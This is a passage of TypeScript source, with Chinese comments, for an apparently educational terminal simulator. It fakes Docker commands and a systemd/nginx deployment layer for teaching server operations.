    if (!state.images[name]) return result(state, [noSuchImage(name)], `本地没有 ${name} 镜像：先 docker images 看看有哪些`, "images", "error");
    const users = Object.entries(state.containers).filter(([, c]) => c.image === name).map(([n]) => n);
    if (users.length && !args.includes("-f")) {
      return result(state, [err(`Error response from daemon: conflict: unable to delete ${name}:latest (must be forced) - image is being used by stopped container ${state.containers[users[0]]?.id || users[0]}`)], `删除失败：容器 ${users[0]} 还在用这个镜像，先 docker rm ${users[0] || ""}`.trim(), "images", "error");
    }
    delete state.images[name];
    return result(state, [ok(`Untagged: ${name}:latest`), ok(`Deleted: sha256:ops-lab-${name}`)], `删除了镜像 ${name}`, "images", "docker-rmi");
  }
  if (sub === "volume") {
    if (args[0] === "create") {
      // --driver / --opt 后面跟的都是选项值，真正的卷名要跳过它们才找得到
      const name = dockerNameArg(args.slice(1)) || "vol-" + (state.volumes.length + 1);
      if (state.volumes.includes(name)) return result(state, [err(`A volume named ${name} already exists`)], `卷 ${name} 已经存在了`, "volumes", "error");
      state.volumes.push(name);
      return result(state, [ok(name)], `创建了持久化数据卷 ${name}`, "volumes", "docker-volume");
    }
    if (args[0] === "inspect") {
      const name = dockerNameArg(args.slice(1)) || "appdata";
      if (!state.volumes.includes(name)) return result(state, [err(`Error: No such volume: ${name}`)], `没有名为 ${name} 的数据卷`, "volumes", "error");
      return result(state, [{ text: JSON.stringify([{ CreatedAt: "2026-09-10T10:24:01Z", Driver: "local", Labels: null, Mountpoint: `/var/lib/docker/volumes/${name}/_data`, Name: name, Options: null, Scope: "local" }], null, 4) }], `看了卷 ${name} 的详情（含挂载点）`, "volumes", "docker-volume-inspect");
    }
    return result(state, [{ text: "DRIVER    VOLUME NAME\n" + state.volumes.map((v) => "local     " + v).join("\n") }], "查看了数据卷列表", "volumes", "docker-volume-ls");
  }
  if (sub === "network") {
    if (args[0] === "create") {
      const name = dockerNameArg(args.slice(1)) || "appnet";
      if (state.networks.includes(name)) return result(state, [err(`Error response from daemon: network with name ${name} already exists`)], `网络 ${name} 已经存在了`, "networks", "error");
      state.networks.push(name);
      return result(state, [ok(name)], `创建了自定义网络 ${name}`, "networks", "docker-network-create");
    }
    if (args[0] === "connect") {
      const naive = args.slice(1).filter((a) => !a.startsWith("-"));
      const network = naive[0] || "appnet";
      const container = naive[1] || "web";
      if (!state.networks.includes(network)) return result(state, [err(`Error response from daemon: network ${network} not found`)], `没有 ${network} 这个网络：先 docker network create`, "networks", "error");
      if (!state.containers[container]) return result(state, [noSuchContainer(container)], `没有名为 ${container} 的容器可以接入网络`, "networks", "error");
      return result(state, [ok(container)], `把 ${container} 接到了 ${network} 网络上`, "networks", "docker-network-connect");
    }
    if (args[0] === "inspect") {
      const name = dockerNameArg(args.slice(1)) || "bridge";
      if (!state.networks.includes(name)) return result(state, [err(`Error: No such network: ${name}`)], `没有 ${name} 这个网络`, "networks", "error");
      const containers = Object.entries(state.containers).filter(([_, c]) => c.status === "running").map(([n]) => n);
      return result(state, [{ text: JSON.stringify([{ Name: name, Id: "8f2a1b3c4d5e6f70", Driver: "bridge", Containers: containers.length ? containers.reduce((acc, n) => { acc[n] = { Name: n }; return acc; }, {} as Record<string, { Name: string }>) : {} }], null, 4) }], `检查了网络 ${name} 中的容器`, "networks", "docker-network-inspect");
    }
    // host 网络的驱动就是 host、none 的驱动是 null —— 真机 docker network ls 就这么写
    const driverOf = (n: string) => (n === "host" ? "host" : n === "none" ? "null" : "bridge");
    return result(state, [{ text: "NETWORK ID     NAME      DRIVER    SCOPE\n" + state.networks.map((n) => `${Math.random().toString(16).slice(2, 14).padEnd(15)}${n.padEnd(10)}${driverOf(n).padEnd(10)}local`).join("\n") }], "查看了 Docker 网络", "networks", "docker-network");
  }
  if (sub === "compose") {
    const action = args[0] || "up";
    if (action === "up") {
      const services = [
        { service: "web", container: "opslab-web-1", image: "nginx", ports: "0.0.0.0:8080->80/tcp" },
        { service: "db", container: "opslab-db-1", image: "postgres", ports: "5432/tcp" },
        { service: "cache", container: "opslab-cache-1", image: "redis", ports: "6379/tcp" },
      ];
      state.compose = { project: "opslab", services };
      services.forEach((s) => {
        if (!state.images[s.image]) state.images[s.image] = { tag: "latest", size: "142MB" };
        state.containers[s.container] = { image: s.image, status: "running", ports: s.ports, id: Math.random().toString(16).slice(2, 14).padEnd(12, "0") };
      });
      return result(state, [info("[+] Running 3/3"), ok(" \u2714 Network opslab_default  Created"), ok(" \u2714 Container opslab-db-1    Started"), ok(" \u2714 Container opslab-cache-1 Started"), ok(" \u2714 Container opslab-web-1   Started")], "compose 按 yml 一次起了 3 个服务容器", "containers", "docker-compose-up");
    }
    if (action === "ps") {
      if (!state.compose) return result(state, [err("no configuration file provided: not found")], "当前目录没有 docker-compose.yml：先 docker compose up -d 把服务栈起起来", "containers", "error");
      const body = state.compose.services.map((s) => `${s.container.padEnd(18)}${(s.image + ":latest").padEnd(14)}"/entrypoint.sh" ${s.service.padEnd(11)}Up 10 seconds    ${s.ports}`).join("\n");
      return result(state, [{ text: `NAME              IMAGE          COMMAND           SERVICE     STATUS           PORTS\n${body}` }], "看到了服务栈里 3 个容器的运行状态", "containers", "docker-compose-ps");
    }
    if (action === "down") {
      if (!state.compose) return result(state, [err("no configuration file provided: not found")], "先 docker compose up -d，再 down", "containers", "error");
      const lines = state.compose.services.map((s) => { delete state.containers[s.container]; return ok(` \u2714 Container ${s.container}  Removed`); });
      state.compose = null;
      return result(state, [info("[+] Running 4/4"), ...lines, ok(" \u2714 Network opslab_default  Removed")], "停掉并删除了整个服务栈（容器和网络都清掉了）", "containers", "docker-compose-down");
    }
    return result(state, [err(`docker: 'compose ${action}' is not a docker command.`)], "compose 支持 up / ps / down", "terminal", "error");
  }
  if (sub === "events") {
    const since = dockerFlag(args, "--since") || "1h";
    return result(state, [{ text: "2026-09-10T10:24:01.123456789Z container create 8f2a1b3c4d (image=nginx:latest, name=web)\n2026-09-10T10:24:01.456789123Z network connect 9c3d4e5f6a7b (container=8f2a1b3c4d, name=bridge)\n2026-09-10T10:24:02.001234567Z container start 8f2a1b3c4d (image=nginx:latest, name=web)\n2026-09-10T10:24:05.789012345Z health_status: healthy 8f2a1b3c4d (image=nginx:latest, name=web)\n2026-09-10T10:25:00.234567890Z container stop 8f2a1b3c4d (image=nginx:latest, name=web)" }], `拉到了最近 ${since} 的容器事件流水`, "containers", "docker-events");
  }
  if (sub === "system") { if (args[0] === "df") return result(state, [{ text: "TYPE            TOTAL     ACTIVE    SIZE      RECLAIMABLE\nImages          " + Object.keys(state.images).length + "         " + Object.keys(state.images).length + "         " + (Object.values(state.images).reduce((s, i) => s + parseInt(i.size), 0) || 0) + "MB     0B\nContainers      " + Object.keys(state.containers).length + "         " + Object.values(state.containers).filter((c) => c.status === "running").length + "         0B        0B\nLocal Volumes   " + state.volumes.length + "         0         0B        0B" }], "查看了 Docker 空间使用", "engine", "docker-system-df"); if (args[0] === "prune") { const stopped = Object.entries(state.containers).filter(([, c]) => c.status === "stopped").map(([n]) => n); stopped.forEach((n) => delete state.containers[n]); const dangling = Object.keys(state.images).filter((n) => !Object.values(state.containers).some((c) => c.image === n)); dangling.forEach((n) => delete state.images[n]); const lines: ShellLine[] = []; if (stopped.length) lines.push(info(`Deleted Containers:\n${stopped.map((n) => state.containers[n]?.id || n).join("\n")}`)); if (dangling.length) lines.push(info(`Deleted Images:\n${dangling.map((n) => `untagged: ${n}:latest`).join("\n")}`)); lines.push({ text: "Total reclaimed space: 0B" }); return result(state, lines, `清理了停止的容器${dangling.length ? "和没人用的镜像" : ""}`, "engine", "docker-prune"); } }
  if (sub === "container" && args[0] === "prune") { const stopped = Object.entries(state.containers).filter(([_, c]) => c.status === "stopped"); stopped.forEach(([n]) => delete state.containers[n]); return result(state, [{ text: "Total reclaimed space: 0B" }], "清理了停止的容器", "containers", "docker-prune"); }
  if (sub === "stats") {
    const running = Object.entries(state.containers).filter(([, c]) => c.status === "running");
    const head = "CONTAINER       CPU %     MEM USAGE / LIMIT     MEM %     NET I/O         BLOCK I/O";
    const body = running.map(([name], i) => `${name.padEnd(16)}${(0.12 + i * 0.37).toFixed(2)}%    5.2MiB / 256MiB       2.03%     1.2kB / 0B      0B / 0B`).join("\n");
    return result(state, [{ text: body ? `${head}\n${body}` : head }], running.length ? `看了 ${running.length} 个运行中容器的 CPU / 内存占用` : "当前没有运行中的容器，只剩表头", "containers", "docker-stats");
  }
  if (sub === "top") {
    const name = dockerNameArg(args) || "web";
    if (!state.containers[name]) return result(state, [noSuchContainer(name)], `没有名为 ${name} 的容器可以看进程`, "containers", "error");
    return result(state, [{ text: "UID   PID   PPID   C   STIME   TTY   TIME   CMD\nroot  1234  0      0   10:24   ?     0:00   nginx: master process /usr/sbin/nginx\n101   1235  1234   0   10:24   ?     0:00   nginx: worker process" }], `查看了 ${name} 容器内的进程（PID 是容器内的编号）`, "containers", "docker-top");
  }
  if (sub === "cp") {
    const pair = args.filter((a) => !a.startsWith("-"));
    const src = pair[0] || "";
    const [srcName, srcPath] = src.includes(":") ? [src.split(":")[0], src.split(":").slice(1).join(":")] : ["", ""];
    if (srcName && !state.containers[srcName]) return result(state, [noSuchContainer(srcName)], `没有名为 ${srcName} 的容器可以复制文件`, "containers", "error");
    const dest = pair[1] || "";
    const destName = dest.includes(":") ? dest.split(":")[0] : "";
    if (destName && !state.containers[destName]) return result(state, [noSuchContainer(destName)], `没有名为 ${destName} 的容器可以复制文件`, "containers", "error");
    if (srcName && dest && !destName) {
      // 从容器往宿主机拿文件：文件真的落在当前目录，docker cp 成功后是静默的
      const hostFile = dest.replace(/^\.\//, "");
      state.files[hostFile] = `user  nginx;\nworker_processes  auto;\n\nevents {\n    worker_connections  1024;\n}`;
      return result(state, [], `把容器里的 ${srcPath} 复制成了宿主机的 ${hostFile}（真机同样静默）`, "filesystem", "docker-cp");
    }
    return result(state, [], `把宿主机的 ${src || "文件"} 复制进了容器（真机同样静默）`, "containers", "docker-cp");
  }
  if (sub === "save") {
    const image = dockerNameArg(args) || "nginx";
    if (!state.images[image]) return result(state, [noSuchImage(image)], `本地没有 ${image} 镜像，先 docker pull`, "images", "error");
    const file = dockerFlag(args, "-o") || `${image}.tar`;
    state.files[file] = "(tar archive)";
    return result(state, [], `镜像已经导出成 ${file}（真机同样静默）`, "images", "docker-save");
  }
  if (sub === "load") {
    const file = dockerFlag(args, "-i") || "nginx.tar";
    if (!state.files[file]) return result(state, [err(`open ${file}: no such file or directory`)], `当前目录没有 ${file}：先用 docker save -o 导出`, "images", "error");
    return result(state, [{ text: `Loaded image: ${file.replace(/\.tar$/, "")}:latest` }], `从 ${file} 导入了镜像`, "images", "docker-load");
  }
  if (sub === "tag") {
    const pair = args.filter((a) => !a.startsWith("-"));
    const source = pair[0] || "demo";
    const target = pair[1] || "myregistry/demo:v1";
    if (!state.images[source]) return result(state, [noSuchImage(source)], `本地没有 ${source} 镜像可以打标签`, "images", "error");
    return result(state, [], `给 ${source} 打上了新标签 ${target}（真机同样静默，用 docker images 能看到）`, "images", "docker-tag");
  }
  if (sub === "push") {
    const target = dockerNameArg(args) || "myregistry/demo:v1";
    const repo = target.split(":")[0];
    const tag = target.includes(":") ? target.split(":")[1] : "latest";
    // 真机 push 的最后一行是 digest 行 —— 没有 "Pushed to registry" 这句话
    return result(state, [ok(`The push refers to repository [${repo}]`), ok(`${tag}: digest: sha256:${Math.random().toString(16).slice(2, 18)} size: 1874`)], `把 ${target} 推到了远程仓库（教学模拟：没有真的联网）`, "images", "docker-push");
  }
  if (sub === "login") return result(state, [ok("Login Succeeded")], "登录了镜像仓库", "registry", "docker-login");
  if (sub === "swarm" && args[0] === "init") return result(state, [ok("Swarm initialized: current node is now a manager.")], "初始化了 Docker Swarm 集群", "engine", "docker-swarm");
  if (sub === "service" && args[0] === "create") return result(state, [ok("Service created")], "创建了集群服务", "containers", "docker-service");
  if (sub === "service" && args[0] === "ls") return result(state, [{ text: "ID            NAME      MODE      REPLICAS   IMAGE\nabc123456789  swarmweb  replicated  3/3       nginx:latest" }], "查看了集群服务列表", "containers", "docker-service");
  if (sub === "stack" && args[0] === "deploy") return result(state, [ok("Creating network..."), ok("Creating service..."), ok("Stack deployed")], "部署了服务栈", "containers", "docker-stack");
  if (sub === "stack" && args[0] === "ls") return result(state, [{ text: "NAME      SERVICES   ORCHESTRATION\nmystack   3          Swarm" }], "查看了服务栈列表", "containers", "docker-stack");
  if (sub === "help") return result(state, [{ text: "Usage:  docker [OPTIONS] COMMAND\n\nManagement Commands:\n  system      Manage Docker\n  volume      Manage volumes\n  network     Manage networks\n  container   Manage containers\n  image       Manage images\n\nCommands:\n  version     Show the Docker version information\n  info        Display system-wide information\n  pull        Download an image from a registry\n  images      List images\n  build       Build an image from a Dockerfile\n  run         Create and run a new container from an image\n  ps          List containers\n  logs        Fetch the logs of a container\n  exec        Execute a command in a running container\n  inspect     Return low-level information on Docker objects\n  stop        Stop one or more running containers\n  start       Start one or more stopped containers\n  restart     Restart one or more containers\n  rm          Remove one or more containers\n  rmi         Remove one or more images\n  stats       Display a live stream of container resource usage\n  top         Display the running processes of a container\n  cp          Copy files/folders between a container and the local filesystem\n  save        Save one or more images to a tar archive\n  load        Load an image from a tar archive\n  tag         Create a tag TARGET_IMAGE that refers to SOURCE_IMAGE\n  push        Upload an image to a registry\n  login       Authenticate to a registry\n  compose     Docker Compose (up / ps / down)\n  events      Get real time events from the server\n  swarm       Manage Swarm\n  service     Manage services\n  stack       Manage Swarm stacks\n\n  volume      create / ls / inspect\n  network     create / ls / inspect / connect\n  system      df / prune" }], "查看了 Docker 教学命令", "terminal", "help");
  return result(state, [err(`docker: '${sub || command}' is not a docker command.`), { text: "See 'docker --help'" }], "Docker 命令未识别", "terminal", "error");
}

/* ═══════════════════════════════════════════════════════════════
   部署实战（Deploy）—— 在 Linux 底座上长出来的那批「发布动词」

   这一层不造新世界：文件、权限、管道、通配符、sudo 全部原样走 executeLinux，
   只有发布相关的动词在这里被拦下来。所有状态都落在真东西上：
     · 应用怎么起 → 读 /etc/systemd/system/*.service 原文（ExecStart / Environment*）
     · 听哪个端口 → 读它自己的配置文件（application.yml / .env / Environment=PORT=）
     · 谁在听     → state.listeners（ss -lntp 读的就是它）
     · nginx 行为 → 读 nginx.conf 原文解析出来的 server / location，不另存一份「我以为的配置」
   所以「配置写错 → 真的 502 / 真的 404」不是演出来的，是算出来的。
   ═══════════════════════════════════════════════════════════════ */

/** 这些动词由部署层接管，其余全部交给 Linux 引擎 */
const DEPLOY_VERBS = new Set([
  "nginx", "curl", "wget", "journalctl", "kill", "pkill", "killall",
  "systemctl", "service", "ps", "top", "hostname", "which",
  "mvn", "npm", "pnpm", "yarn", "node", "go", "java", "uvicorn",
  "python", "python3", "pip", "pip3", "pm2", "docker", "unzip",
]);

/** which 的输出表（真机上这些都在 PATH 里） */
const DEPLOY_BIN: Record<string, string> = {
  java: "/usr/bin/java", javac: "/usr/bin/javac", mvn: "/usr/bin/mvn",
  node: "/usr/bin/node", npm: "/usr/bin/npm", npx: "/usr/bin/npx",
  pnpm: "/usr/local/bin/pnpm", yarn: "/usr/local/bin/yarn",
  go: "/usr/local/go/bin/go", python3: "/usr/bin/python3", python: "/usr/bin/python3",
  pip3: "/usr/bin/pip3", uvicorn: "/usr/local/bin/uvicorn",
  nginx: "/usr/sbin/nginx", systemctl: "/usr/bin/systemctl", service: "/usr/sbin/service",
  journalctl: "/usr/bin/journalctl", docker: "/usr/bin/docker", pm2: "/usr/local/bin/pm2",
  curl: "/usr/bin/curl", wget: "/usr/bin/wget", unzip: "/usr/bin/unzip",
  kill: "/usr/bin/kill", pkill: "/usr/bin/pkill", which: "/usr/bin/which",
  ss: "/usr/bin/ss", tar: "/usr/bin/tar", vim: "/usr/bin/vim", git: "/usr/bin/git",
  ps: "/usr/bin/ps", top: "/usr/bin/top", hostname: "/usr/bin/hostname",
};

const DEPLOY_HOSTNAME = "ops-lab-web01";

/* ─── systemd unit 文件：真解析，不猜 ─────────────────────────── */

type DeployUnit = {
  name: string;
  path: string;
  description?: string;
  execStart?: string;
  execArgs: string[];
  workingDirectory?: string;
  environment: Record<string, string>;
  environmentFile?: string;
  user?: string;
};

function deployAppMap(state: ShellState): Record<string, DeployApp> {
  if (!state.deployApps) state.deployApps = {};
  return state.deployApps;
}

function deployHomeOf(state: ShellState): string {
  return getLinuxUser(state).home;
}

/** ops-api / ops-api.service 都认 */
function deployUnitKey(raw: string): string {
  return raw.replace(/\.service$/, "");
}

function findDeployApp(state: ShellState, raw: string): DeployApp | undefined {
  const apps = state.deployApps || {};
  const key = deployUnitKey(raw);
  if (apps[key]) return apps[key];
  return Object.values(apps).find((a) => deployUnitKey(a.unit) === key);
}

function parseDeployUnit(name: string, path: string, content: string): DeployUnit {
  const unit: DeployUnit = { name, path, execArgs: [], environment: {} };
  for (const rawLine of content.split("\n")) {
    const line = rawLine.trim();
    if (!line || line.startsWith("#") || line.startsWith("[")) continue;
    const eq = line.indexOf("=");
    if (eq < 0) continue;
    const key = line.slice(0, eq).trim();
    const value = line.slice(eq + 1).trim();
    if (key === "Description") unit.description = value;
    else if (key === "ExecStart") {
      unit.execStart = value;
      unit.execArgs = value.split(/\s+/).filter(Boolean);
    } else if (key === "WorkingDirectory") unit.workingDirectory = value;
    else if (key === "EnvironmentFile") unit.environmentFile = value.replace(/^-/, "");
    else if (key === "User") unit.user = value;
    else if (key === "Environment") {
      for (const pair of value.match(/[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|\S+)/g) || []) {
        const idx = pair.indexOf("=");
        unit.environment[pair.slice(0, idx)] = pair.slice(idx + 1).replace(/^"|"$/g, "");
      }
    }
  }
  return unit;
}

/** 把 /etc/systemd/system/<name>.service 读出来（没有就 null） */
function readDeployUnit(state: ShellState, raw: string): { unit: DeployUnit; node: FsNode } | null {
  const root = state.linuxFs!;
  const name = deployUnitKey(raw);
  const path = `/etc/systemd/system/${name}.service`;
  const node = getNode(root, path);
  if (!node || node.type !== "file" || !node.content) return null;
  return { unit: parseDeployUnit(name, path, node.content), node };
}

/** 从任意一段文本里抠出端口：application.yml / .env / Environment= / --port */
function deployPortFromText(text: string): number | undefined {
  const patterns = [
    /server\.port\s*[:=]\s*["']?(\d{2,5})/,
    /SERVER_PORT\s*[:=]\s*["']?(\d{2,5})/,
    /\bPORT\s*[:=]\s*["']?(\d{2,5})/,
    /--(?:server\.)?port[= ](\d{2,5})/,
    /^\s*port:\s*["']?(\d{2,5})/m,
    /"port"\s*:\s*(\d{2,5})/,
  ];
  for (const re of patterns) {
    const m = re.exec(text);
    if (m) return Number(m[1]);
  }
  return undefined;
}

/** 端口解析顺序：unit 里的 Environment → EnvironmentFile → 应用自己的配置文件 → ExecStart 上的 --port */
function resolveDeployPort(state: ShellState, app: DeployApp | undefined, unit: DeployUnit | null): number | undefined {
  const root = state.linuxFs!;
  const home = deployHomeOf(state);
  if (unit) {
    if (unit.environment.PORT) return Number(unit.environment.PORT);
    if (unit.environment.SERVER_PORT) return Number(unit.environment.SERVER_PORT);
    if (unit.environmentFile) {
      const envFile = getNode(root, resolvePath("/", unit.environmentFile, home));
      if (envFile && envFile.type === "file" && envFile.content) {
        const fromEnv = deployPortFromText(envFile.content);
        if (fromEnv) return fromEnv;
      }
    }
    const fromArgs = unit.execArgs.join(" ");
    if (fromArgs.includes("--port") || fromArgs.includes("-p ")) {
      const fromExec = deployPortFromText(fromArgs);
      if (fromExec) return fromExec;
    }
  }
  if (app?.configFile) {
    const dir = unit?.workingDirectory || app.dir;
    const node = getNode(root, resolvePath(dir, app.configFile, home));
    if (node && node.type === "file" && node.content) {
      const fromConfig = deployPortFromText(node.content);
      if (fromConfig) return fromConfig;
    }
  }
  return app?.port;
}

/* ─── 应用日志（journalctl 读的就是这些文件） ──────────────────── */

function deployLog(state: ShellState, app: DeployApp, lines: string[]) {
  if (!lines.length) return;
  const root = state.linuxFs!;
  const home = deployHomeOf(state);
  const path = app.logFile || `/var/log/apps/${deployUnitKey(app.unit)}.log`;
  const resolved = resolvePath("/", path, home);
  const node = getNode(root, resolved);
  const text = lines.join("\n");
  if (node && node.type === "file") {
    // 补一行换行再追加：种子里那份 log 结尾没有 \n，直接拼上去会变成「上一行的后半截接着新时间戳」
    node.content = (node.content ? node.content.replace(/\n*$/, "\n") : "") + text + "\n";
    node.size = node.content.length;
    node.modified = new Date();
  } else {
    // 日志目录可能还没人建过（pm2 的 ~/.pm2/logs 就是 pm2 自己创建的）
    makeDirs(root, dirname(resolved), "deploy", "deploy", 0o755);
    makeFile(root, resolved, text + "\n", "deploy", "deploy", 0o644);
  }
}

/** 日志时间戳：真机日志前缀就是它 */
function deployStamp(): string {
  const d = new Date();
  const p = (n: number) => String(n).padStart(2, "0");
  return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())} ${p(d.getHours())}:${p(d.getMinutes())}:${p(d.getSeconds())}`;
}

function deployJournalStamp(): string {
  const d = new Date();
  const p = (n: number) => String(n).padStart(2, "0");
  const months = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
  return `${months[d.getMonth()]} ${String(d.getDate()).padStart(2, " ")} ${p(d.getHours())}:${p(d.getMinutes())}:${p(d.getSeconds())}`;
}

function deployNextPid(state: ShellState): number {
  const apps = Object.keys(state.deployApps || {}).length;
  return 2417 + apps * 7;
}

/* ─── 启动 / 停止一个应用 ─────────────────────────────────────── */

type DeployStartResult = { ok: boolean; lines: ShellLine[]; logLines: string[]; port?: number; pid?: number };

function deployStartLog(app: DeployApp, port: number, pid: number): string[] {
  const stamp = deployStamp();
  if (app.lang === "java") {
    return [
      `${stamp}.317  INFO ${pid} --- [           main] o.s.b.w.embedded.tomcat.TomcatWebServer  : Tomcat initialized with port(s): ${port} (http)`,
      `${stamp}.980  INFO ${pid} --- [           main] o.s.b.w.embedded.tomcat.TomcatWebServer  : Tomcat started on port(s): ${port} (http) with context path ''`,
      `${stamp}.104  INFO ${pid} --- [           main] c.o.OpsApiApplication                    : Started OpsApiApplication in 3.284 seconds (JVM running for 3.796)`,
    ];
  }
  if (app.lang === "go") {
    return [`${deployStamp().replace(/-/g, "/").replace(" ", " ")} listening on :${port}`];
  }
  if (app.lang === "python") {
    return [
      `INFO:     Started server process [${pid}]`,
      "INFO:     Waiting for application startup.",
      "INFO:     Application startup complete.",
      `INFO:     Uvicorn running on http://0.0.0.0:${port} (Press CTRL+C to quit)`,
    ];
  }
  if (app.framework === "nuxt") {
    return [
      "Listening on http://0.0.0.0:" + port,
    ];
  }
  return [
    "   ▲ Next.js 16.3.4",
    `   - Local:        http://localhost:${port}`,
    `   - Network:      http://0.0.0.0:${port}`,
    "",
    " ✓ Starting...",
    " ✓ Ready in 412ms",
  ];
}

/** 端口被占时各家框架自己的原话 —— 不统一改写，学生以后要认的就是这些字 */
function deployBindError(app: DeployApp, port: number): string[] {
  if (app.lang === "java") {
    return [
      "***************************",
      "APPLICATION FAILED TO START",
      "***************************",
      "",
      "Description:",
      "",
      `Web server failed to start. Port ${port} was already in use.`,
      "",
      "Action:",
      "",
      `Identify and stop the process that's listening on port ${port} or configure this application to listen on another port.`,
    ];
  }
  if (app.lang === "go") return [`listen tcp :${port}: bind: address already in use`];
  if (app.lang === "python") return [`ERROR:    [Errno 98] Address already in use`];
  return [`Error: listen EADDRINUSE: address already in use :::${port}`];
}

function deployMissingEnvError(app: DeployApp, keys: string[]): string[] {
  if (app.lang === "python") {
    const key = keys[0];
    return [
      "Traceback (most recent call last):",
      `  File "${app.dir}/app/main.py", line 9, in <module>`,
      "    from app.config import settings",
      `  File "${app.dir}/app/config.py", line 14, in <module>`,
      "    settings = Settings()",
      "  File \"/srv/.venv/lib/python3.11/site-packages/pydantic_settings/main.py\", line 71, in __init__",
      "    super().__init__(**__pydantic_self__._settings_build_values(...))",
      "  File \"/srv/.venv/lib/python3.11/site-packages/pydantic/main.py\", line 341, in __init__",
      "    raise validation_error",
      "pydantic_core._pydantic_core.ValidationError: 1 validation error for Settings",
      key,
      "  Field required [type=missing, input_value={}, input_type=dict]",
    ];
  }
  if (app.lang === "go") {
    return [`level=fatal msg="missing required env ${keys[0]}"`];
  }
  if (app.lang === "java") {
    return [
      "***************************",
      "APPLICATION FAILED TO START",
      "***************************",
      "",
      "Description:",
      "",
      `Could not resolve placeholder '${keys[0]}' in value "\${${keys[0]}}"`,
    ];
  }
  return [`Error: Missing required environment variable: ${keys[0]}`];
}

/** 这条 ExecStart 参数是不是「项目自己的产物」—— 系统里的程序（/usr/bin/java、/usr/bin/node）
    不进教学文件树，查它们只会把「明明是项目没构建」误报成「系统没装 java」，
    所以要查的只有：构建产物（jar/js/mjs/py）、相对路径入口（./bin/ops-api）、
    以及项目自己的绝对路径（/srv/ops-chat/.venv/bin/uvicorn）。 */
function isDeployArtifactPath(token: string): boolean {
  if (/^\/(usr|bin|sbin|lib)\//.test(token)) return false;
  return /\.(jar|mjs|js|py)$/.test(token) || token.startsWith("./") || token.startsWith("../") || token.startsWith("/");
}

/** 真的去启动：校验产物在不在、端口通不通、必需的环境变量齐不齐 */
function deployStartApp(state: ShellState, app: DeployApp, unit: DeployUnit | null): DeployStartResult {
  const root = state.linuxFs!;
  const home = deployHomeOf(state);
  const apps = deployAppMap(state);

  if (app.status === "Running") {
    return { ok: false, lines: [err(`${deployUnitKey(app.unit)} is already running (pid ${app.pid})`)], logLines: [] };
  }

  // 1) 产物/入口真的存在吗（jar / 二进制 / server.js / app/main.py）
  const execTokens = (unit?.execArgs || app.start.split(/\s+/)).filter((t) => !t.startsWith("-"));
  const workDir = unit?.workingDirectory || app.dir;
  const program = execTokens[0] || "";
  const candidates = execTokens.filter(isDeployArtifactPath);
  for (const token of candidates) {
    const abs = token.startsWith("/") ? token : resolvePath(workDir, token, home);
    const node = getNode(root, abs);
    if (!node) {
      // 报错要说人话：被执行的那个文件不存在，是 systemd 自己起不来（Failed at step EXEC）；
      // 参数里的产物不存在（jar / server.js），是那个程序自己找不到文件
      const missing = token === program
        ? [`${deployUnitKey(app.unit)}.service: Failed at step EXEC spawning ${abs}: No such file or directory`]
        : app.lang === "java"
          ? [`Error: Unable to access jarfile ${token}`]
          : [`/usr/bin/env: '${token}': No such file or directory`];
      deployLog(state, app, missing);
      app.status = "Failed";
      return { ok: false, lines: missing.map(err), logLines: missing };
    }
  }

  // 2) 需要环境变量而环境文件不在 → 进程起来了又立刻崩（systemd 会报 exit-code）
  const required = app.env || [];
  const env: Record<string, string> = { ...(unit?.environment || {}) };
  if (unit?.environmentFile) {
    const envNode = getNode(root, resolvePath("/", unit.environmentFile, home));
    if (!envNode || envNode.type !== "file") {
      const keys = required.length ? required : ["PORT"];
      const lines = deployMissingEnvError(app, keys);
      deployLog(state, app, lines);
      app.status = "Failed";
      return { ok: false, lines: lines.map(alert), logLines: lines };
    }
    for (const line of (envNode.content || "").split("\n")) {
      const m = /^\s*([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)$/.exec(line);
      if (m) env[m[1]] = m[2].replace(/^"|"$/g, "");
    }
  }
  const missingKeys = required.filter((k) => !env[k]);
  if (missingKeys.length) {
    const lines = deployMissingEnvError(app, missingKeys);
    deployLog(state, app, lines);
    app.status = "Failed";
    return { ok: false, lines: lines.map(alert), logLines: lines };
  }

  // 3) 端口：配置里写多少就是多少；被别人占着就起不来
  const port = resolveDeployPort(state, app, unit);
  if (!port) {
    const lines = [`Error: no port configured for ${deployUnitKey(app.unit)}`];
    deployLog(state, app, lines);
    app.status = "Failed";
    return { ok: false, lines: lines.map(err), logLines: lines };
  }
  const taken = (state.listeners || []).find((l) => l.port === port);
  if (taken) {
    const lines = deployBindError(app, port);
    deployLog(state, app, lines);
    app.status = "Failed";
    return { ok: false, lines: lines.map(alert), logLines: lines };
  }

  // 4) 真起来了：进程 + 监听端口 + 日志
  const pid = deployNextPid(state);
  app.status = "Running";
  app.port = port;
  app.pid = pid;
  app.loaded = true;
  apps[deployUnitKey(app.unit)] = app;
  state.listeners = [...(state.listeners || []).filter((l) => l.port !== port), {
    proto: "tcp",
    bind: "0.0.0.0",
    port,
    process: deployProcessName(app),
    pid,
    fd: 6,
  }];
  const logLines = deployStartLog(app, port, pid);
  deployLog(state, app, logLines);
  return { ok: true, lines: logLines.map((t) => ({ text: t })), logLines, port, pid };
}

function deployProcessName(app: DeployApp): string {
  if (app.lang === "java") return "java";
  if (app.lang === "go") return deployUnitKey(app.unit);
  if (app.lang === "python") return "uvicorn";
  return "node";
}

function deployStopApp(state: ShellState, app: DeployApp, signal = "SIGTERM"): boolean {
  if (app.status !== "Running") return false;
  const pid = app.pid;
  state.listeners = (state.listeners || []).filter((l) => l.pid !== pid);
  app.status = "Stopped";
  app.pid = undefined;
  // SIGKILL 不留遗言：真机上 kill -9 的进程不会写「我收到了信号」——日志里什么都没有
  if (signal !== "SIGKILL") {
    const stamp = deployStamp();
    deployLog(state, app, app.lang === "java"
      ? [`${stamp}.612  INFO ${pid} --- [ionShutdownHook] o.s.b.w.e.tomcat.GracefulShutdown        : Commencing graceful shutdown. Waiting for active requests to complete`]
      : [`${deployJournalStamp()} ops-lab-web01 ${deployProcessName(app)}[${pid}]: shutting down`]);
  }
  return true;
}

/* ─── nginx：配置真解析 ───────────────────────────────────────── */

type NginxLocation = {
  prefix: string;
  root?: string;
  alias?: string;
  tryFiles?: string;
  proxyPass?: { host: string; port: number };
  index?: string;
};

type NginxServer = {
  file: string;
  line: number;
  listen: number;
  serverName: string;
  root?: string;
  index?: string;
  tryFiles?: string;
  locations: NginxLocation[];
};

type NginxParse = { servers: NginxServer[]; errors: string[]; files: string[] };

